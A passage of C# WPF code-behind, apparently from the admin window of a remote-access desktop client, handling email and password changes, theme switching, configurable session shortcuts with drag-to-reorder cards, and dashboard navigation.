            var res = await _sessionClient.RequestEmailChangeAsync(newEmail, currentPassword);
            ProfileEmailPasswordBox.Clear();
            ProfileNewEmailBox.Clear();
            ShowInlineFeedback(ProfileEmailStatusText, res.Message, InlineFeedbackKind.Success);
            StartEmailChangePolling();
        }
        catch (Exception ex)
        {
            ShowInlineFeedback(ProfileEmailStatusText, UserFriendlyErrorMapper.ToFriendlyMessage(ex), InlineFeedbackKind.Error);
        }
        finally
        {
            ProfileRequestEmailChangeButton.IsEnabled = true;
        }
    }

    private void StartEmailChangePolling()
    {
        StopEmailChangePolling();
        var started = DateTimeOffset.UtcNow;
        _emailChangePollTimer = new DispatcherTimer { Interval = TimeSpan.FromSeconds(6) };
        _emailChangePollTimer.Tick += async (_, _) =>
        {
            if (!_sessionClient.IsSignedIn || DateTimeOffset.UtcNow - started > TimeSpan.FromMinutes(20))
            {
                StopEmailChangePolling();
                return;
            }

            try
            {
                await _sessionClient.GetCurrentUserAsync();
            }
            catch (Exception ex) when (
                ex.Message.Contains("(401)", StringComparison.Ordinal)
                || ex.Message.Contains("401", StringComparison.Ordinal))
            {
                StopEmailChangePolling();
                await HandleSessionInvalidatedAsync(
                    "Your login email address was changed. Sign in again with the updated email address.");
            }
            catch
            {
                // Keep polling; transient network errors are not credential changes.
            }
        };
        _emailChangePollTimer.Start();
    }

    private void StopEmailChangePolling()
    {
        _emailChangePollTimer?.Stop();
        _emailChangePollTimer = null;
    }

    private async Task HandleSessionInvalidatedAsync(string message)
    {
        if (_handlingSessionInvalidation)
            return;
        _handlingSessionInvalidation = true;
        try
        {
            StopEmailChangePolling();
            if (_sessionClient.IsSignedIn)
                await SignOutProgrammaticallyAsync();
            ShowTemporaryGlobalError(message);
            SetActivityStatus(message);
            AuthPortalHeadingText.Text = "User Sign-In";
            AuthPortalSubtitleText.Text = message;
            AuthActivationPanel.Visibility = Visibility.Collapsed;
        }
        finally
        {
            _handlingSessionInvalidation = false;
        }
    }

    private void ProfileChangePasswordButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => ProfileChangePasswordButton_ClickCoreAsync(sender, e), "ProfileChangePasswordButton_Click");

    private async Task ProfileChangePasswordButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        var curr = ProfileCurrentPasswordBox.Password;
        var next = ProfileNewPasswordBox.Password;
        var confirm = ProfileConfirmPasswordBox.Password;
        if (string.IsNullOrEmpty(curr) || string.IsNullOrEmpty(next) || string.IsNullOrEmpty(confirm))
        {
            ShowInlineFeedback(ProfilePasswordStatusText, "Fill in current password, new password, and confirmation.", InlineFeedbackKind.Error);
            return;
        }
        if (!string.Equals(next, confirm, StringComparison.Ordinal))
        {
            ShowInlineFeedback(ProfilePasswordStatusText, "The new passwords do not match.", InlineFeedbackKind.Error);
            return;
        }
        if (string.Equals(curr, next, StringComparison.Ordinal))
        {
            ShowInlineFeedback(ProfilePasswordStatusText, "No changes were made.", InlineFeedbackKind.NoChange);
            return;
        }
        if (!PasswordPolicyValidator.TryValidate(next, out var policyError))
        {
            ShowInlineFeedback(ProfilePasswordStatusText, policyError, InlineFeedbackKind.Error);
            return;
        }

        ProfileChangePasswordButton.IsEnabled = false;
        ClearInlineFeedback(ProfilePasswordStatusText);
        try
        {
            var res = await _sessionClient.ChangePasswordAsync(curr, next, confirm);
            ProfileCurrentPasswordBox.Clear();
            ProfileNewPasswordBox.Clear();
            ProfileConfirmPasswordBox.Clear();
            var message = "Password updated successfully. Sign in again with your new password.";
            await SignOutProgrammaticallyAsync();
            AuthPortalHeadingText.Text = "User Sign-In";
            AuthPortalSubtitleText.Text = message;
            SetActivityStatus(message);
        }
        catch (Exception ex)
        {
            var message = UserFriendlyErrorMapper.ToFriendlyMessage(ex);
            var kind = message.Contains("same", StringComparison.OrdinalIgnoreCase)
                || message.Contains("unchanged", StringComparison.OrdinalIgnoreCase)
                ? InlineFeedbackKind.NoChange
                : InlineFeedbackKind.Error;
            ShowInlineFeedback(ProfilePasswordStatusText, kind == InlineFeedbackKind.NoChange ? "No changes were made." : message, kind);
        }
        finally
        {
            ProfileChangePasswordButton.IsEnabled = true;
        }
    }

    private static Color RoleCapsuleColor(string? roleDisplay) => roleDisplay switch
    {
        "PRIMARY ADMINISTRATOR" => Color.FromRgb(0xC8, 0x9B, 0x2C),
        "ADMINISTRATOR" => Color.FromRgb(0x0E, 0x9F, 0x76),
        _ => Color.FromRgb(0x1D, 0x4E, 0xD8)
    };

    private void ApplyAccountRoleCapsule(string? roleDisplay)
    {
        AccountRoleText.Text = roleDisplay ?? string.Empty;
        AccountRoleCapsuleBorder.Background = new SolidColorBrush(RoleCapsuleColor(roleDisplay));
    }

    internal static string GetCurrentAppVersion()
    {
        var raw = typeof(MainWindow).Assembly
            .GetCustomAttribute<AssemblyInformationalVersionAttribute>()?.InformationalVersion
            ?? typeof(MainWindow).Assembly.GetName().Version?.ToString(3)
            ?? "1.0.0";
        var plusIdx = raw.IndexOf('+');
        return plusIdx >= 0 ? raw[..plusIdx] : raw;
    }



    internal void OpenFirstRunWizardIfNeeded()

    {

        var wizard = new FirstRunWizardWindow(_configStore, _sessionClient)

        {

            Owner = IsLoaded ? this : null

        };

        ThemeManager.ApplyTheme(_currentTheme, wizard.Resources);

        wizard.ShowDialog();



        var updatedCfg = _configStore.Load();

        if (!string.IsNullOrWhiteSpace(updatedCfg.BackendBaseUrl))

        {

            BackendUrlBox.Text = updatedCfg.BackendBaseUrl;

            ServerUrlSettingsBox.Text = updatedCfg.BackendBaseUrl;

            ConfigStatusText.Text = "Sign in to continue.";

        }



        if (_sessionClient.IsSignedIn)

        {

            SignInButton.IsEnabled = true;

            NavSignOutButton.IsEnabled = true;

            RefreshAllButton.IsEnabled = true;

            
            _adminVm.NotifyAuthChanged();

            _ = _adminVm.RefreshAllAsync();

        }



        SyncChromeFromViewModel();

    }



    internal void ToggleTheme(AppThemeMode? explicitMode = null)

    {

        _currentTheme = explicitMode ?? (_currentTheme == AppThemeMode.Light ? AppThemeMode.Dark : AppThemeMode.Light);

        ThemeManager.ApplyTheme(_currentTheme);
        ThemeManager.ApplyTheme(_currentTheme, Resources);
        UpdateHeaderThemeVisual();

        var cfg = _configStore.Load();
        cfg.Theme = ThemeManager.ToConfigString(_currentTheme);
        _configStore.Save(cfg);
    }

    private void HeaderThemeToggleButton_Click(object sender, RoutedEventArgs e) =>
        ToggleTheme(_currentTheme == AppThemeMode.Dark ? AppThemeMode.Light : AppThemeMode.Dark);

    private void UpdateHeaderThemeVisual()
    {
        if (HeaderSunIcon is null || HeaderMoonIcon is null || HeaderThemeToggleButton is null)
            return;
        var dark = _currentTheme == AppThemeMode.Dark;
        HeaderSunIcon.Visibility = dark ? Visibility.Visible : Visibility.Collapsed;
        HeaderMoonIcon.Visibility = dark ? Visibility.Collapsed : Visibility.Visible;
        HeaderThemeToggleButton.ToolTip = dark ? "Switch to light mode" : "Switch to dark mode";
    }

    private bool IsShortcutBox(DependencyObject? element) => element is TextBox box
        && (ReferenceEquals(box, ControlModeShortcutBox)
            || ReferenceEquals(box, ExitFullScreenShortcutBox)
            || ReferenceEquals(box, PrivacyModeShortcutBox)
            || ReferenceEquals(box, AudioToggleShortcutBox)
            || ReferenceEquals(box, MicrophoneToggleShortcutBox)
            || ReferenceEquals(box, CameraToggleShortcutBox)
            || ReferenceEquals(box, DisconnectShortcutBox));

    private void OnGlobalShortcutFocusChanged(object sender, KeyboardFocusChangedEventArgs e) =>
        _shortcutMonitor?.SetShortcutRecordingActive(IsShortcutBox(e.NewFocus as DependencyObject));

    private void OnShortcutTextChanged(object sender, TextChangedEventArgs e)
    {
        if (_suppressShortcutDirty || !IsLoaded)
            return;
        if (e.OriginalSource is not TextBox box || !IsShortcutBox(box))
            return;

        SaveShortcutsButton.Content = "Save Shortcuts *";
        ShortcutSettingsStatusText.Foreground = (Brush)FindResource("WarningTextBrush");
        ShortcutSettingsStatusText.Text = "Unsaved changes - click Save Shortcuts to apply all edits.";
    }

    private void UpdateRemoteShortcutScope()
    {
        var detachedViewerActive = _remoteFloatingWindow is { IsVisible: true }
            || _remoteFullScreenWindow is { IsVisible: true };
        _shortcutMonitor?.SetRemoteScreenActive(
            _adminVm.CurrentSection == AdminNavSection.LeoAccess || detachedViewerActive);
    }

    private void DisconnectShortcutBox_PreviewKeyDown(object sender, KeyEventArgs e) =>
        RecordShortcut(DisconnectShortcutBox, e);

    private void ControlModeShortcutBox_PreviewKeyDown(object sender, KeyEventArgs e) =>
        RecordShortcut(ControlModeShortcutBox, e);

    private void ExitFullScreenShortcutBox_PreviewKeyDown(object sender, KeyEventArgs e) =>
        RecordShortcut(ExitFullScreenShortcutBox, e);

    private void PrivacyModeShortcutBox_PreviewKeyDown(object sender, KeyEventArgs e) =>
        RecordShortcut(PrivacyModeShortcutBox, e);

    private void AudioToggleShortcutBox_PreviewKeyDown(object sender, KeyEventArgs e) =>
        RecordShortcut(AudioToggleShortcutBox, e);

    private void MicrophoneToggleShortcutBox_PreviewKeyDown(object sender, KeyEventArgs e) =>
        RecordShortcut(MicrophoneToggleShortcutBox, e);

    private void CameraToggleShortcutBox_PreviewKeyDown(object sender, KeyEventArgs e) =>
        RecordShortcut(CameraToggleShortcutBox, e);

    private Border? _shortcutCardDragSource;
    private Border? _shortcutCardDragPlaceholder;
    private Border? _shortcutCardDragHover;
    private Grid? _shortcutCardLayoutGrid;
    private Point _shortcutCardDragStartPoint;
    private Point _shortcutCardDragPointerOffset;
    private Point _shortcutCardDragBaseOrigin;
    private bool _shortcutCardDragActive;
    private readonly Dictionary<Border, (int Row, int Column)> _shortcutCardDragBaseCells = new();

    private void AttachShortcutCardDragSwap()
    {
        foreach (var card in ShortcutCards())
        {
            card.AllowDrop = false;
            card.PreviewMouseLeftButtonDown += ShortcutCard_PreviewMouseLeftButtonDown;
            card.PreviewMouseMove += ShortcutCard_PreviewMouseMove;
            card.PreviewMouseLeftButtonUp += ShortcutCard_PreviewMouseLeftButtonUp;
            card.LostMouseCapture += ShortcutCard_LostMouseCapture;
        }
    }

    private Border[] ShortcutCards() =>
    [
        ControlModeShortcutCard,
        ExitFullScreenShortcutCard,
        PrivacyModeShortcutCard,
        AudioToggleShortcutCard,
        MicrophoneToggleShortcutCard,
        CameraToggleShortcutCard,
        DisconnectShortcutCard
    ];

    private static string ShortcutCardKey(Border card) => card.Name switch
    {
        nameof(ControlModeShortcutCard) => "ControlMode",
        nameof(ExitFullScreenShortcutCard) => "ExitFullScreen",
        nameof(PrivacyModeShortcutCard) => "PrivacyMode",
        nameof(AudioToggleShortcutCard) => "AudioToggle",
        nameof(MicrophoneToggleShortcutCard) => "MicrophoneToggle",
        nameof(CameraToggleShortcutCard) => "CameraToggle",
        nameof(DisconnectShortcutCard) => "Disconnect",
        _ => card.Name
    };

    private static readonly string[] DefaultShortcutCardOrder =
    [
        "ControlMode", "ExitFullScreen", "PrivacyMode",
        "AudioToggle", "MicrophoneToggle", "CameraToggle", "Disconnect"
    ];

    private void ApplyShortcutCardOrder(IReadOnlyList<string>? order)
    {
        var cardsByKey = ShortcutCards().ToDictionary(ShortcutCardKey, StringComparer.Ordinal);
        var orderedKeys = order is { Count: > 0 }
            ? order.Where(cardsByKey.ContainsKey).Distinct(StringComparer.Ordinal).ToList()
            : DefaultShortcutCardOrder.ToList();
        foreach (var key in DefaultShortcutCardOrder)
        {
            if (!orderedKeys.Contains(key, StringComparer.Ordinal))
                orderedKeys.Add(key);
        }

        for (var index = 0; index < orderedKeys.Count; index++)
        {
            var card = cardsByKey[orderedKeys[index]];
            Grid.SetRow(card, index / 3);
            Grid.SetColumn(card, index % 3);
        }
    }

    private void PersistShortcutCardOrder()
    {
        if (_configStore is null)
            return;
        var ordered = ShortcutCards()
            .OrderBy(Grid.GetRow)
            .ThenBy(Grid.GetColumn)
            .Select(ShortcutCardKey)
            .ToArray();
        var config = _configStore.Load();
        config.ShortcutCardOrder = ordered;
        _configStore.Save(config);
    }

    private void ShortcutCard_PreviewMouseLeftButtonDown(object sender, MouseButtonEventArgs e)
    {
        if (e.ChangedButton != MouseButton.Left)
            return;
        if (FindVisualParent<System.Windows.Controls.Primitives.ScrollBar>(e.OriginalSource as DependencyObject) is not null)
            return;
        if (sender is not Border card)
            return;

        _shortcutCardDragSource = card;
        _shortcutCardDragStartPoint = e.GetPosition(this);
        _shortcutCardDragPointerOffset = e.GetPosition(card);
    }

    private void ShortcutCard_PreviewMouseMove(object sender, MouseEventArgs e)
    {
        if (_shortcutCardDragSource is null
            || !ReferenceEquals(sender, _shortcutCardDragSource)
            || e.LeftButton != MouseButtonState.Pressed)
        {
            return;
        }

        if (!_shortcutCardDragActive)
        {
            var position = e.GetPosition(this);
            if (Math.Abs(position.X - _shortcutCardDragStartPoint.X) < SystemParameters.MinimumHorizontalDragDistance
                && Math.Abs(position.Y - _shortcutCardDragStartPoint.Y) < SystemParameters.MinimumVerticalDragDistance)
            {
                return;
            }

            BeginShortcutCardDrag();
            if (!_shortcutCardDragActive)
                return;
        }

        e.Handled = true;
        UpdateShortcutCardDrag(_shortcutCardLayoutGrid is { } layoutGrid
            ? e.GetPosition(layoutGrid)
            : e.GetPosition(this));
    }

    private void BeginShortcutCardDrag()
    {
        var source = _shortcutCardDragSource;
        if (source is null || _shortcutCardLayoutGrid is not null)
            return;

        var grid = source.Parent as Grid ?? FindVisualParent<Grid>(source);
        if (grid is null)
            return;

        _shortcutCardLayoutGrid = grid;
        _shortcutCardDragActive = true;
        _shortcutCardDragBaseCells.Clear();
        foreach (var card in ShortcutCards())
            _shortcutCardDragBaseCells[card] = (Grid.GetRow(card), Grid.GetColumn(card));

        _shortcutCardDragBaseOrigin = source.TranslatePoint(new Point(0, 0), grid);
        Panel.SetZIndex(source, 1000);
        source.Opacity = 0.94;
        source.RenderTransform = new TranslateTransform();
        source.CaptureMouse();
        _shortcutCardDragPlaceholder = CreateShortcutDragPlaceholder(source);
        grid.Children.Add(_shortcutCardDragPlaceholder);
    }

    private static Border CreateShortcutDragPlaceholder(Border source)
    {
        var accent = new SolidColorBrush(Color.FromRgb(37, 99, 235));
        accent.Freeze();
        var shape = new System.Windows.Shapes.Rectangle
        {
            Stroke = accent,
            StrokeThickness = 1.5,
            StrokeDashArray = new DoubleCollection { 4, 3 },
            RadiusX = 8,
            RadiusY = 8,
            Fill = new SolidColorBrush(Color.FromArgb(28, 37, 99, 235))
        };
        var placeholder = new Border
        {
            Child = shape,
            Background = Brushes.Transparent,
            IsHitTestVisible = false,
            Margin = source.Margin,
            CornerRadius = new CornerRadius(8)
        };
        Grid.SetRow(placeholder, Grid.GetRow(source));
        Grid.SetColumn(placeholder, Grid.GetColumn(source));
        Panel.SetZIndex(placeholder, 0);
        return placeholder;
    }

    private void UpdateShortcutCardDrag(Point pointer)
    {
        var source = _shortcutCardDragSource;
        var grid = _shortcutCardLayoutGrid;
        if (source is null || grid is null || _shortcutCardDragPlaceholder is null)
            return;

        var offsetX = pointer.X - _shortcutCardDragBaseOrigin.X - _shortcutCardDragPointerOffset.X;
        var offsetY = pointer.Y - _shortcutCardDragBaseOrigin.Y - _shortcutCardDragPointerOffset.Y;
        if (source.RenderTransform is TranslateTransform translate)
        {
            translate.X = offsetX;
            translate.Y = offsetY;
        }

        var hit = grid.InputHitTest(pointer) as DependencyObject;
        var hover = hit is null
            ? null
            : ShortcutCards()
                .FirstOrDefault(card => !ReferenceEquals(card, source) && IsVisualWithin(hit, card));
        if (!ReferenceEquals(hover, _shortcutCardDragHover))
        {
            _shortcutCardDragHover = hover;
            PreviewShortcutCardDrop(hover);
        }
    }

    private void PreviewShortcutCardDrop(Border? hover)
    {
        var source = _shortcutCardDragSource;
        var grid = _shortcutCardLayoutGrid;
        var placeholder = _shortcutCardDragPlaceholder;
        if (source is null || grid is null || placeholder is null)
            return;

        var positions = ShortcutCards()
            .Where(card => !ReferenceEquals(card, source))
            .ToDictionary(card => card, card => card.TranslatePoint(new Point(0, 0), grid));

        var sourceCell = _shortcutCardDragBaseCells[source];
        foreach (var card in ShortcutCards())
        {
            if (ReferenceEquals(card, source))
                continue;
            var cell = ReferenceEquals(card, hover)
                ? sourceCell
                : _shortcutCardDragBaseCells[card];
            Grid.SetRow(card, cell.Row);
            Grid.SetColumn(card, cell.Column);
        }

        var placeholderCell = hover is not null
            ? _shortcutCardDragBaseCells[hover]
            : sourceCell;
        Grid.SetRow(placeholder, placeholderCell.Row);
        Grid.SetColumn(placeholder, placeholderCell.Column);
        grid.UpdateLayout();

        foreach (var pair in positions)
            AnimateShortcutCardSwap(pair.Key, grid, pair.Value);
    }

    private void ShortcutCard_PreviewMouseLeftButtonUp(object sender, MouseButtonEventArgs e)
    {
        if (_shortcutCardDragActive)
            CompleteShortcutCardDrag();
        _shortcutCardDragSource = null;
    }

    private void ShortcutCard_LostMouseCapture(object sender, MouseEventArgs e)
    {
        if (_shortcutCardDragActive)
            CompleteShortcutCardDrag();
    }

    private void CompleteShortcutCardDrag()
    {
        var source = _shortcutCardDragSource;
        var grid = _shortcutCardLayoutGrid;
        var placeholder = _shortcutCardDragPlaceholder;
        var hover = _shortcutCardDragHover;
        if (source is null || grid is null)
            return;

        _shortcutCardDragActive = false;
        _shortcutCardLayoutGrid = null;
        _shortcutCardDragHover = null;
        _shortcutCardDragPlaceholder = null;

        var currentPosition = source.TranslatePoint(new Point(0, 0), grid);
        var sourceCell = _shortcutCardDragBaseCells[source];
        var targetCell = hover is not null
            ? _shortcutCardDragBaseCells[hover]
            : sourceCell;
        Grid.SetRow(source, targetCell.Row);
        Grid.SetColumn(source, targetCell.Column);
        grid.UpdateLayout();
        AnimateShortcutCardSwap(source, grid, currentPosition);
        source.Opacity = 1;

        if (placeholder is not null)
            grid.Children.Remove(placeholder);

        try { source.ReleaseMouseCapture(); } catch { }
        Panel.SetZIndex(source, 0);

        if (hover is not null)
        {
            PersistShortcutCardOrder();
            ShortcutSettingsStatusText.Foreground = (Brush)FindResource("SuccessBrush");
            ShortcutSettingsStatusText.Text = "Shortcut boxes swapped.";
        }

        _shortcutCardDragBaseCells.Clear();
    }

    private static void AnimateShortcutCardSwap(Border card, Grid grid, Point oldPosition)
    {
        var newPosition = card.TranslatePoint(new Point(0, 0), grid);
        var offsetX = oldPosition.X - newPosition.X;
        var offsetY = oldPosition.Y - newPosition.Y;
        if (Math.Abs(offsetX) < 0.5 && Math.Abs(offsetY) < 0.5)
            return;

        var transform = new TranslateTransform(offsetX, offsetY);
        card.RenderTransform = transform;
        var oldZIndex = Panel.GetZIndex(card);
        Panel.SetZIndex(card, 20);

        var easing = new CubicEase { EasingMode = EasingMode.EaseOut };
        var duration = TimeSpan.FromMilliseconds(220);
        var animateX = new DoubleAnimation(0, duration)
        {
            EasingFunction = easing,
            FillBehavior = FillBehavior.Stop
        };
        var animateY = new DoubleAnimation(0, duration)
        {
            EasingFunction = easing,
            FillBehavior = FillBehavior.Stop
        };
        animateY.Completed += (_, _) =>
        {
            card.RenderTransform = Transform.Identity;
            Panel.SetZIndex(card, oldZIndex);
        };

        transform.BeginAnimation(TranslateTransform.XProperty, animateX, HandoffBehavior.SnapshotAndReplace);
        transform.BeginAnimation(TranslateTransform.YProperty, animateY, HandoffBehavior.SnapshotAndReplace);
    }

    private void RecordShortcut(TextBox box, KeyEventArgs e)
    {
        e.Handled = true;
        var key = e.Key == Key.System ? e.SystemKey : e.Key;
        if (key is Key.None
            or Key.LeftCtrl or Key.RightCtrl
            or Key.LeftAlt or Key.RightAlt
            or Key.LeftShift or Key.RightShift
            or Key.LWin or Key.RWin)
        {
            return;
        }

        var virtualKey = KeyInterop.VirtualKeyFromKey(key);
        var modifiers = Keyboard.Modifiers;
        if (!RemoteShortcutMonitor.TryFormatShortcut(
                virtualKey,
                modifiers.HasFlag(ModifierKeys.Alt),
                modifiers.HasFlag(ModifierKeys.Control),
                modifiers.HasFlag(ModifierKeys.Shift),
                out var recorded,
                out var error))
        {
            ShortcutSettingsStatusText.Foreground = (Brush)FindResource("DangerBrush");
            ShortcutSettingsStatusText.Text = error;
            return;
        }

        box.Text = recorded;
        ShortcutSettingsStatusText.Foreground = (Brush)FindResource("SuccessBrush");
        ShortcutSettingsStatusText.Text = $"Recorded {recorded}. Select Save Shortcuts to apply it.";
    }

    private void SaveShortcutsButton_Click(object sender, RoutedEventArgs e)
    {
        var inputs = new (string Label, TextBox Box)[]
        {
            ("Switch control mode", ControlModeShortcutBox),
            ("Exit full screen", ExitFullScreenShortcutBox),
            ("Toggle Privacy Mode", PrivacyModeShortcutBox),
            ("Audio on/off", AudioToggleShortcutBox),
            ("Microphone on/off", MicrophoneToggleShortcutBox),
            ("Camera on/off", CameraToggleShortcutBox),
            ("Disconnect session", DisconnectShortcutBox)
        };

        var values = new string[inputs.Length];
        for (var i = 0; i < inputs.Length; i++)
        {
            if (!RemoteShortcutMonitor.TryValidateShortcut(inputs[i].Box.Text, out values[i], out var error))
            {
                ShortcutSettingsStatusText.Foreground = (Brush)FindResource("DangerBrush");
                ShortcutSettingsStatusText.Text = $"{inputs[i].Label}: {error}";
                return;
            }
        }

        if (values.Distinct(StringComparer.OrdinalIgnoreCase).Count() != values.Length)
        {
            var duplicateValues = values
                .GroupBy(v => v, StringComparer.OrdinalIgnoreCase)
                .Where(g => g.Count() > 1)
                .Select(g => g.Key)
                .ToHashSet(StringComparer.OrdinalIgnoreCase);
            foreach (var input in inputs)
            {
                var duplicate = duplicateValues.Contains(input.Box.Text.Trim());
                if (duplicate)
                {
                    input.Box.BorderBrush = (Brush)FindResource("DangerBrush");
                    input.Box.BorderThickness = new Thickness(2);
                }
                else
                {
                    input.Box.ClearValue(Control.BorderBrushProperty);
                    input.Box.ClearValue(Control.BorderThicknessProperty);
                }
            }
            ShortcutSettingsStatusText.Foreground = (Brush)FindResource("DangerBrush");
            ShortcutSettingsStatusText.Text = "Each shortcut must be different. Highlighted fields are duplicates.";
            return;
        }

        try
        {
            _suppressShortcutDirty = true;
            var config = _configStore.Load();
            config.ControlModeShortcut = values[0];
            config.ExitFullScreenShortcut = values[1];
            config.PrivacyModeShortcut = values[2];
            config.AudioToggleShortcut = values[3];
            config.MicrophoneToggleShortcut = values[4];
            config.CameraToggleShortcut = values[5];
            config.DisconnectShortcut = values[6];
            _configStore.Save(config);

            _exitFullScreenShortcut = values[1];
            _privacyModeShortcut = values[2];
            _audioToggleShortcut = values[3];
            _microphoneToggleShortcut = values[4];
            _cameraToggleShortcut = values[5];
            _disconnectShortcut = values[6];
            _shortcutMonitor?.UpdateShortcut(values[0]);
            _shortcutMonitor?.UpdateDisconnectShortcut(values[6]);
            ApplyOverlayShortcuts();
            ControlModeShortcutBox.Text = values[0];
            ExitFullScreenShortcutBox.Text = values[1];
            PrivacyModeShortcutBox.Text = values[2];
            AudioToggleShortcutBox.Text = values[3];
            MicrophoneToggleShortcutBox.Text = values[4];
            CameraToggleShortcutBox.Text = values[5];
            DisconnectShortcutBox.Text = values[6];
            foreach (var input in inputs)
            {
                input.Box.ClearValue(Control.BorderBrushProperty);
                input.Box.ClearValue(Control.BorderThicknessProperty);
            }
            ShortcutSettingsStatusText.Foreground = (Brush)FindResource("SuccessBrush");
            ShortcutSettingsStatusText.Text =
                $"Saved. Control: {values[0]}; Exit: {values[1]}; Privacy: {values[2]}; Audio: {values[3]}; Mic: {values[4]}; Camera: {values[5]}; Disconnect: {values[6]}.";
        }
        catch (Exception ex)
        {
            ShortcutSettingsStatusText.Foreground = (Brush)FindResource("DangerBrush");
            ShortcutSettingsStatusText.Text = $"Could not save the shortcuts: {UserFriendlyErrorMapper.ToFriendlyMessage(ex)}";
        }
        finally
        {
            _suppressShortcutDirty = false;
            SaveShortcutsButton.Content = "Save Shortcuts";
        }
    }

    private void ResetShortcutDefaultsButton_Click(object sender, RoutedEventArgs e)
    {
        _suppressShortcutDirty = true;
        try
        {
            ControlModeShortcutBox.Text = "Alt+M";
            ExitFullScreenShortcutBox.Text = "Esc";
            PrivacyModeShortcutBox.Text = "Alt+P";
            AudioToggleShortcutBox.Text = "Alt+A";
            MicrophoneToggleShortcutBox.Text = "Alt+V";
            CameraToggleShortcutBox.Text = "Alt+C";
            DisconnectShortcutBox.Text = "Alt+D";
        }
        finally
        {
            _suppressShortcutDirty = false;
        }

        SaveShortcutsButton.Content = "Save Shortcuts *";
        ShortcutSettingsStatusText.Foreground = (Brush)FindResource("WarningTextBrush");
        ShortcutSettingsStatusText.Text = "Defaults loaded. Click Save Shortcuts to apply them.";
    }

    private void ApplyOverlayShortcuts()
    {
        var args = new[]
        {
            _exitFullScreenShortcut,
            _privacyModeShortcut,
            _audioToggleShortcut,
            _microphoneToggleShortcut,
            _cameraToggleShortcut
        };
        _remoteFullScreenWindow?.SetShortcuts(args[0], args[1], args[2], args[3], args[4]);
        _remoteFloatingWindow?.SetShortcuts(args[0], args[1], args[2], args[3], args[4]);
        _shortcutMonitor?.UpdateRemoteShortcuts(args[1], args[2], args[3], args[4]);
    }

    private void LaunchSetupWizardButton_Click(object sender, RoutedEventArgs e) => OpenFirstRunWizardIfNeeded();



    private void HomeAddComputerButton_Click(object sender, RoutedEventArgs e)
    {
        NavigateToSection(AdminNavSection.Invitations);
        Dispatcher.BeginInvoke(() => InvitationsView.BringIntoView(),
            DispatcherPriority.Background);
    }



    private void HomeHelpButton_Click(object sender, RoutedEventArgs e)
        => _ = RunUiActionAsync(() => HomeHelpButton_ClickCoreAsync(sender, e), "HomeHelpButton_Click");

    private async Task HomeHelpButton_ClickCoreAsync(object sender, RoutedEventArgs e)
    {
        if (!_adminVm.IsAdmin)
        {
            NavigateToSection(AdminNavSection.Help);
            return;
        }

        NavigateToSection(AdminNavSection.Settings);
        _ = Dispatcher.BeginInvoke(() => AdminDiagnosticsCard?.BringIntoView(), DispatcherPriority.Background);
        await ExecuteDiagnosticsRunAsync();
    }



    private void KpiCard_MouseLeftButtonUp(object sender, MouseButtonEventArgs e)
    {
        if (sender is not FrameworkElement card || card.Tag is not string tag)
            return;

        e.Handled = true;
        switch (tag)
        {
            case "SavedComputers":
                OpenDevicesWithFilter("All");
                break;
            case "Online":
                NavigateToSection(AdminNavSection.Overview);
                Dispatcher.BeginInvoke(() =>
                {
                    OverviewOnlineSection.BringIntoView();
                    BlinkOnlineNowSectionAsync();
                }, DispatcherPriority.Background);
                break;
            case "Offline":
                OpenDevicesWithFilter("Offline");
                break;
            case "ActiveConnections":
                OpenDevicesWithFilter("Active");
                break;
            case "AwaitingApproval":
                NavigateToSection(AdminNavSection.Overview);
                Dispatcher.BeginInvoke(() =>
                {
                    OverviewPendingSection.BringIntoView();
                    BlinkAwaitingApprovalSectionAsync();
                }, DispatcherPriority.Background);
                break;
            case "OpenInvitations":
                OpenActiveInvitations();
                break;
        }
    }

    private void OpenDevicesWithFilter(string filter)
    {
        NavigateToSection(AdminNavSection.Devices);
        SelectComboItemByContent(DeviceStatusFilterCombo, filter);
        _adminVm.DeviceStatusFilter = filter;
    }

    private void OpenActiveInvitations()
    {
        NavigateToSection(AdminNavSection.Invitations);
        SelectComboItemByContent(InvitationLinkFilterCombo, "Active");
        _adminVm.InvitationLinkFilter = "Active";
        Dispatcher.BeginInvoke(
            () => InvitationLinksSection.BringIntoView(),
            DispatcherPriority.Background);
    }

    private static void SelectComboItemByContent(ComboBox? combo, string content)
    {
        if (combo is null)
            return;

        var item = combo.Items
            .OfType<ComboBoxItem>()
            .FirstOrDefault(candidate =>
                string.Equals(candidate.Content as string, content, StringComparison.OrdinalIgnoreCase));
        if (item is not null)
            combo.SelectedItem = item;
    }

    private async void BlinkOnlineNowSectionAsync()
    {
        var originalBorder = OverviewOnlineSection.BorderBrush;
        var originalEffect = OverviewOnlineSection.Effect;
        try
        {
            OverviewOnlineSection.BorderBrush =
                TryFindResource("SuccessBorderBrush") as Brush ?? originalBorder;
            OverviewOnlineSection.Effect =
                TryFindResource("SuccessGlow") as System.Windows.Media.Effects.Effect;
            var blink = new DoubleAnimation(1, 0.45, TimeSpan.FromMilliseconds(220))
            {
                AutoReverse = true,
                RepeatBehavior = new RepeatBehavior(3)
            };
            OverviewOnlineSection.BeginAnimation(OpacityProperty, blink);
            await Task.Delay(TimeSpan.FromMilliseconds(1600));
        }
        catch
        {
            // A navigation away during the highlight must not surface a UI exception.
        }
        finally
        {
            OverviewOnlineSection.BeginAnimation(OpacityProperty, null);
            OverviewOnlineSection.Opacity = 1;
            OverviewOnlineSection.BorderBrush = originalBorder;
            OverviewOnlineSection.Effect = originalEffect;
        }
    }

    private async void BlinkAwaitingApprovalSectionAsync()
    {
        var originalBorder = OverviewPendingSection.BorderBrush;
        try
        {
            OverviewPendingSection.BorderBrush =
                TryFindResource("WarningBorderBrush") as Brush ?? originalBorder;
            var blink = new DoubleAnimation(1, 0.45, TimeSpan.FromMilliseconds(220))
            {
                AutoReverse = true,
                RepeatBehavior = new RepeatBehavior(3)
            };
            OverviewPendingSection.BeginAnimation(OpacityProperty, blink);
            await Task.Delay(TimeSpan.FromMilliseconds(1600));
        }
        catch
        {
            // A navigation away during the highlight must not surface a UI exception.
        }
        finally
        {
            OverviewPendingSection.BeginAnimation(OpacityProperty, null);
            OverviewPendingSection.Opacity = 1;
            OverviewPendingSection.BorderBrush = originalBorder;
        }
    }

    private void OverviewPendingList_SelectionChanged(object sender, SelectionChangedEventArgs e)
    {
        var selected = OverviewPendingList.SelectedItem is DeviceDto;
        OverviewApprovePendingButton.Visibility = selected ? Visibility.Visible : Visibility.Collapsed;
        OverviewRejectPendingButton.Visibility = selected ? Visibility.Visible : Visibility.Collapsed;
    }

    private void OverviewApprovePendingButton_Click(object sender, RoutedEventArgs e)
